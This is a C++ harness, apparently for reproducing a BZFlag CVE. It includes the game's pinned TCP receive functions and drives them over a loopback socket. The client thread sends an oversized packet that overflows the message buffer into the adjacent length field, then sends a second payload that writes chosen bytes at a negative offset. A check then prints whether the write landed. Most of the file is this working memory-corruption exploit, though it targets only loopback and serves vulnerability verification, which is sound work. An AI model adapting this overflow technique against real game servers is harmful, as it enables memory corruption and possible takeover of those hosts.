// BZFlag CVE-2026-130849 harness.  The two NetHandler functions below are
// included verbatim from a pinned release tarball by extract.py; everything
// else here is a stub providing the symbols they reference.  A real IPv4
// loopback TCP connection supplies the bytes consumed by the pinned recv().
#include <cerrno>
#include <cstddef>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <new>
#include <string>
#include <thread>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <vector>

const int MaxPacketLen = 1024;
enum RxStatus
{
    ReadAll,
    ReadPart,
    ReadHuge,
    ReadReset,
    ReadError,
    ReadDiscon
};
const uint16_t MsgUDPLinkEstablished = 0x7777; // chosen code is 0, never this

static void logDebugMessage(int, const char*, ...) {}
static void callNetworkDataLog(bool, bool, const unsigned char*, unsigned int, void*) {}
static const void* nboUnpackUShort(const void* b, uint16_t& i)
{
    const uint8_t* p = (const uint8_t*)b;
    i = (uint16_t)((p[0] << 8) | p[1]);
    return p + 2;
}
static int getErrno() { return errno; }

struct PlayerInfo
{
    const char* getCallSign() const { return "harness"; }
};

// Pinned member adjacency is preserved: tcplen immediately follows tcpmsg.
// The earlier NetHandler members are unused by the two extracted functions.
class NetHandler
{
public:
    char tcpmsg[MaxPacketLen];
    int tcplen;
    bool closed;
    int playerIndex;
    int fd;
    bool acceptUDP;
    bool udpout;
    PlayerInfo* info;

    explicit NetHandler(int _fd)
        : tcplen(0), closed(false), playerIndex(0), fd(_fd),
          acceptUDP(false), udpout(false), info(NULL)
    {
        memset(tcpmsg, 0, sizeof(tcpmsg));
    }
    void closing() { closed = true; }
    RxStatus tcpReceive();
    RxStatus receive(size_t length, bool* retry = NULL);
};

#include FN_INC

static void put16(uint8_t* p, uint16_t v)
{
    p[0] = (uint8_t)(v >> 8);
    p[1] = (uint8_t)(v & 0xff);
}

int main(int argc, char** argv)
{
    const char* mode = argc > 1 ? argv[1] : "asan";
    const char* cas = argc > 2 ? argv[2] : "write";
    uint16_t decl = (strcmp(cas, "safe") == 0) ? 1020 : 1024;

    int listenfd = socket(AF_INET, SOCK_STREAM, 0);
    if (listenfd < 0) return 90;
    int one = 1;
    setsockopt(listenfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = 0;
    if (bind(listenfd, (struct sockaddr*)&sa, sizeof(sa)) != 0) return 91;
    socklen_t sl = sizeof(sa);
    if (getsockname(listenfd, (struct sockaddr*)&sa, &sl) != 0) return 92;
    listen(listenfd, 1);
    uint16_t port = ntohs(sa.sin_port);

    std::thread client([port, decl, cas]() {
        int c = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in a;
        memset(&a, 0, sizeof(a));
        a.sin_family = AF_INET;
        a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        a.sin_port = htons(port);
        for (int i = 0; i < 200 && connect(c, (struct sockaddr*)&a, sizeof(a)) != 0; ++i)
            usleep(10000);
        std::vector<uint8_t> one;
        one.resize(4 + decl, 0x41);
        put16(&one[0], decl);
        put16(&one[2], 0); // code: not MsgUDPLinkEstablished
        if (strcmp(cas, "write") == 0)
        {
            // last four body bytes land in tcplen; receive() then adds 1024,
            // so plant -1040 to leave the read offset at -16 for stage two
            one[1024] = 0xe0;
            one[1025] = 0xfb;
            one[1026] = 0xff;
            one[1027] = 0xff;
        }
        send(c, one.data(), one.size(), MSG_NOSIGNAL);
        usleep(250000);
        std::vector<uint8_t> two;
        if (strcmp(cas, "write") == 0)
        {
            const char* m = "TAUFTAUFTAUFTAUFTAUF";
            two.assign(m, m + 20);
        }
        else
        {
            two.resize(4 + decl, 0x42);
            put16(&two[0], decl);
            put16(&two[2], 0);
        }
        send(c, two.data(), two.size(), MSG_NOSIGNAL);
        usleep(100000);
        close(c);
    });

    struct sockaddr_in ca;
    socklen_t cl = sizeof(ca);
    int fd = accept(listenfd, (struct sockaddr*)&ca, &cl);
    if (fd < 0) return 93;

    char* arena = NULL;
    NetHandler* h;
    if (strcmp(mode, "plain") == 0)
    {
        arena = (char*)malloc(4096);
        h = new (arena + 512) NetHandler(fd);
    }
    else
    {
        h = new NetHandler(fd);
    }

    // let the client's full first stream settle in the socket buffer
    usleep(250000);
    RxStatus r1 = h->tcpReceive();
    fprintf(stderr, "AFTER_R1 r1=%d tcplen=%d\n", (int)r1, h->tcplen);
    int planted_off = h->tcplen;
    usleep(400000);
    RxStatus r2 = h->tcpReceive();

    printf("MODE=%s CASE=%s R1=%d R2=%d TCPLEN=%d PRE=%s\n",
           mode, cas, (int)r1, (int)r2, h->tcplen,
           strcmp(mode, "plain") == 0 ? "yes" : "no");
    if (strcmp(mode, "plain") == 0 && strcmp(cas, "write") == 0)
    {
        printf("DUMP:");
        for (int off = planted_off - 4; off < planted_off + 24; ++off)
            printf(" %02x", (unsigned char)h->tcpmsg[off]);
        printf("\n");
        // wire markers land where the overrun left the recv() destination
        bool ok = planted_off < 0;
        const char* m = "TAUFTAUFTAUFTAUFTAUF";
        for (int i = 0; i < 20; ++i)
            if (h->tcpmsg[planted_off + i] != m[i]) ok = false;
        printf("CHOSEN_BYTES_AT_PLANTED_OFFSET=%s OFFSET=%d\n", ok ? "YES" : "NO", planted_off);
    }
    client.join();
    return 0;
}
